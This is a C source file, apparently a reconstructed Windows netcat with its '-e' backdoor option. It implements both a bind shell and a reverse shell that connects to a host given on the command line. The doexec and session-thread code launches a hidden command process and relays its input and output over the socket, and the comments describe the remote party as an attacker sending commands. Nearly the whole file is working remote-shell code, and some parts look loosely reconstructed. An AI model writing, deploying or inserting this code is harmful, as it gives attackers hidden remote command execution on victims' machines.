//============================================
// Global variables (needed for thread access)
//============================================
WSADATA wsaData;
SOCKET netfd;              // Global for thread access
HANDLE hStdinWrite;        // Global: parent writes commands here
HANDLE hStdoutRead;        // Global: parent reads shell output here
char *progname = NULL;

//============================================
// MAIN - Netcat entry point with -e backdoor
//============================================
int main(int argc, char **argv) {
    struct sockaddr_in addr;
    int o_listen = 0;
    int port = 0;
    char *target_host = NULL;
    int c;
    int one = 1;

    WSAStartup(MAKEWORD(2, 2), &wsaData);

    //===========================
    // Argument Parsing
    //===========================
    while ((c = getopt(argc, argv, "e:g:G:hi:lLno:p:rs:tcuvw:z")) != EOF) {
        switch (c) {
            case 'e':
                progname = optarg;           // BACKDOOR: program to exec
                break;
            case 'h':
                // "nc [-options] hostname port[s] [ports] ..."
                // " -e prog  inbound program to exec [dangerous!!]"
                usage();
                exit(0);
            case 'l':
                o_listen = 1;
                break;
            case 'p':
                port = atoi(optarg);
                break;
            case 'v':
                // verbose mode (not reconstructed)
                break;
            default:
                // Handle other options: -n (numeric), -w (timeout),
                // -z (zero I/O), -t (telnet), -u (UDP), etc.
                break;
        }
    }

    // Positional args: hostname and port (if not -p)
    optind = (optind > 0) ? optind : 1;
    if (optind < argc) {
        target_host = argv[optind];
        if (optind + 1 < argc)
            port = atoi(argv[optind + 1]);
    }

    if (port == 0) {
        // "You have to supply a port"
        bail("no port specified");
    }

    //===========================
    // Network Setup
    //===========================
    if (o_listen) {
        // ---- BIND SHELL ----
        // "Listening on port %d..."
        netfd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (netfd == INVALID_SOCKET) {
            bail("socket creation failed");
        }

        setsockopt(netfd, SOL_SOCKET, SO_REUSEADDR,
                   (const char *)&one, sizeof(one));

        memset(&addr, 0, sizeof(addr));
        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = htonl(INADDR_ANY);
        addr.sin_port = htons((unsigned short)port);

        if (bind(netfd, (struct sockaddr *)&addr, sizeof(addr)) == SOCKET_ERROR) {
            // "Failed to bind to port, error = %s"
            bail("bind failed");
        }

        if (listen(netfd, 1) == SOCKET_ERROR) {
            // "Failed to listen on socket, error = %s"
            bail("listen failed");
        }

        // Block until attacker connects
        int addr_len = sizeof(addr);
        SOCKET clientfd = accept(netfd, (struct sockaddr *)&addr, &addr_len);
        if (clientfd == INVALID_SOCKET) {
            bail("accept failed");
        }

        closesocket(netfd);       // Close the listener
        netfd = clientfd;         // Use the accepted connection

    } else {
        // ---- REVERSE SHELL ----
        netfd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (netfd == INVALID_SOCKET) {
            bail("socket creation failed");
        }

        memset(&addr, 0, sizeof(addr));
        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = inet_addr(target_host);
        addr.sin_port = htons((unsigned short)port);

        if (connect(netfd, (struct sockaddr *)&addr, sizeof(addr)) == SOCKET_ERROR) {
            // "Failed to connect to host, error = %s"
            bail("connect failed");
        }
    }

    //===========================
    // Execute or Relay
    //===========================
    if (progname != NULL) {
        doexec(netfd, progname);
    } else {
        readwrite(netfd);
    }

    closesocket(netfd);
    WSACleanup();
    return 0;
}

//============================================
// Utility - Print error and exit
//============================================
void bail(const char *msg) {
    // "Error: %s - %s" or "Failed to %s, error = %s"
    fprintf(stderr, "%s: %d\n", msg, WSAGetLastError());
    exit(1);
}

//============================================
// DOEXEC - Spawn hidden process bound to socket
//============================================
void doexec(int netfd_param, char *prog) {
    HANDLE hStdoutWrite;   // Child writes stdout here
    HANDLE hStdinRead;     // Child reads stdin from here
    SECURITY_ATTRIBUTES sa;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    char cmdline[256];

    netfd = netfd_param;

    //-----------------------------
    // 1. Create Anonymous Pipes
    //-----------------------------
    sa.nLength = sizeof(SECURITY_ATTRIBUTES);
    sa.bInheritHandle = TRUE;        // CRITICAL: child inherits handles
    sa.lpSecurityDescriptor = NULL;

    if (!CreatePipe(&hStdoutRead, &hStdoutWrite, &sa, 0)) {
        // "Failed to create shell stdout pipe, error = %s"
        bail("Failed to create shell stdout pipe");
    }

    if (!CreatePipe(&hStdinRead, &hStdinWrite, &sa, 0)) {
        // "Failed to create shell stdin pipe, error = %s"
        bail("Failed to create shell stdin pipe");
    }

    //-----------------------------
    // 2. Configure STARTUPINFO
    //    (hide window + redirect I/O)
    //-----------------------------
    GetStartupInfoA(&si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;         // Hidden: no visible cmd.exe window
    si.hStdInput  = hStdinRead;       // Child reads commands from our pipe
    si.hStdOutput = hStdoutWrite;     // Child writes results to our pipe
    si.hStdError  = hStdoutWrite;     // stderr also captured

    //-----------------------------
    // 3. Build command line
    //    (often: "cmd.exe /Q /H" or just the prog string)
    //-----------------------------
    strncpy(cmdline, prog, sizeof(cmdline) - 1);
    cmdline[sizeof(cmdline) - 1] = '\0';

    //-----------------------------
    // 4. Spawn the hidden process
    //-----------------------------
    if (!CreateProcessA(
            NULL,           // Application name
            cmdline,        // Command line (mutable buffer)
            NULL,           // Process attributes
            NULL,           // Thread attributes
            TRUE,           // bInheritHandles = TRUE (pipes!)
            CREATE_NO_WINDOW, // No console window
            NULL,           // Environment (inherit)
            NULL,           // Current directory (inherit)
            &si,            // STARTUPINFO (redirected I/O)
            &pi))           // PROCESS_INFORMATION
    {
        // "Failed to execute shell, error = %s"
        bail("Failed to execute shell");
    }

    //-----------------------------
    // 5. Close child-side handles
    //    (parent doesn't need them)
    //-----------------------------
    CloseHandle(hStdinRead);
    CloseHandle(hStdoutWrite);

    //-----------------------------
    // 6. Bridge: Socket <-> Pipes
    //-----------------------------
    CreateSession(pi.hProcess);

    // Cleanup
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

//============================================
// SESSION - Manage the socket<->pipe bridge
//============================================
typedef struct _SESSION_CTX {
    SOCKET  netfd;
    HANDLE  hStdinWrite;
    HANDLE  hStdoutRead;
    HANDLE  hProcess;
} SESSION_CTX;

void CreateSession(HANDLE hProcess) {
    SESSION_CTX ctx;
    HANDLE hThreads[2];
    DWORD threadId;

    ctx.netfd       = netfd;
    ctx.hStdinWrite = hStdinWrite;
    ctx.hStdoutRead = hStdoutRead;
    ctx.hProcess    = hProcess;

    //-----------------------------
    // Thread 1: SOCKET -> SHELL STDIN
    // (Attacker sends commands)
    //-----------------------------
    hThreads[0] = CreateThread(
        NULL, 0,
        SessionWriteShellThreadFn,
        (LPVOID)&ctx, 0, &threadId);

    if (!hThreads[0]) {
        // "Failed to create ReadShell session thread, error = %s"
        bail("Failed to create WriteShell session thread");
    }

    //-----------------------------
    // Thread 2: SHELL STDOUT -> SOCKET
    // (Shell sends results back)
    //-----------------------------
    hThreads[1] = CreateThread(
        NULL, 0,
        SessionReadShellThreadFn,
        (LPVOID)&ctx, 0, &threadId);

    if (!hThreads[1]) {
        // "Failed to create ReadShell session thread, error = %s"
        bail("Failed to create ReadShell session thread");
    }

    // Block until both threads finish
    WaitForMultipleObjects(2, hThreads, TRUE, INFINITE);

    // Session over - terminate the child process
    TerminateProcess(hProcess, 0);

    CloseHandle(hThreads[0]);
    CloseHandle(hThreads[1]);
}

//============================================
// THREAD: Read from socket -> Write to shell stdin
// (Attacker's commands -> cmd.exe)
//============================================
DWORD WINAPI SessionWriteShellThreadFn(LPVOID param) {
    SESSION_CTX *ctx = (SESSION_CTX *)param;
    char buf[4096];
    int bytesRead;
    DWORD bytesWritten;

    while (1) {
        bytesRead = recv(ctx->netfd, buf, sizeof(buf), 0);

        if (bytesRead <= 0) {
            // Connection closed or error
            break;
        }

        if (!WriteFile(ctx->hStdinWrite, buf, bytesRead, &bytesWritten, NULL)) {
            // "Failed to write to shell stdin, error = %s"
            break;
        }
    }

    // Signal the read thread to stop
    CancelIoEx(ctx->hStdinWrite, NULL);
    return 0;
}

//============================================
// THREAD: Read from shell stdout -> Write to socket
// (cmd.exe output -> attacker)
//============================================
DWORD WINAPI SessionReadShellThreadFn(LPVOID param) {
    SESSION_CTX *ctx = (SESSION_CTX *)param;
    char buf[4096];
    DWORD bytesAvailable;
    DWORD bytesRead;

    while (1) {
        // Non-blocking check: is there data in the pipe?
        if (!PeekNamedPipe(ctx->hStdoutRead, NULL, 0, NULL,
                           &bytesAvailable, NULL)) {
            // Pipe broken - child process likely died
            // "SessionReadShellThreadFn exitted, error = %s"
            break;
        }

        if (bytesAvailable > 0) {
            // Data available - read and forward
            if (!ReadFile(ctx->hStdoutRead, buf,
                          min(bytesAvailable, sizeof(buf)),
                          &bytesRead, NULL)) {
                break;
            }

            if (send(ctx->netfd, buf, bytesRead, 0) == SOCKET_ERROR) {
                break;
            }
        } else {
            // No data - sleep to avoid CPU spin
            Sleep(100);
        }
    }

    return 0;
}

//============================================
// Standard netcat data relay (no -e option)
//============================================
void readwrite(SOCKET fd) {
    char buf[8192];
    int bytesRead, bytesSent;
    fd_set readfds;
    struct timeval tv;

    while (1) {
        FD_ZERO(&readfds);
        FD_SET(fd, &readfds);
        FD_SET(fileno(stdin), &readfds);

        tv.tv_sec = 1;
        tv.tv_usec = 0;

        if (select(fd + 1, &readfds, NULL, NULL, &tv) < 0)
            break;

        if (FD_ISSET(fd, &readfds)) {
            bytesRead = recv(fd, buf, sizeof(buf), 0);
            if (bytesRead <= 0) break;
            fwrite(buf, 1, bytesRead, stdout);
            fflush(stdout);
        }

        if (FD_ISSET(fileno(stdin), &readfds)) {
            bytesRead = fread(buf, 1, sizeof(buf), stdin);
            if (bytesRead <= 0) break;
            bytesSent = send(fd, buf, bytesRead, 0);
            if (bytesSent <= 0) break;
        }
    }
}
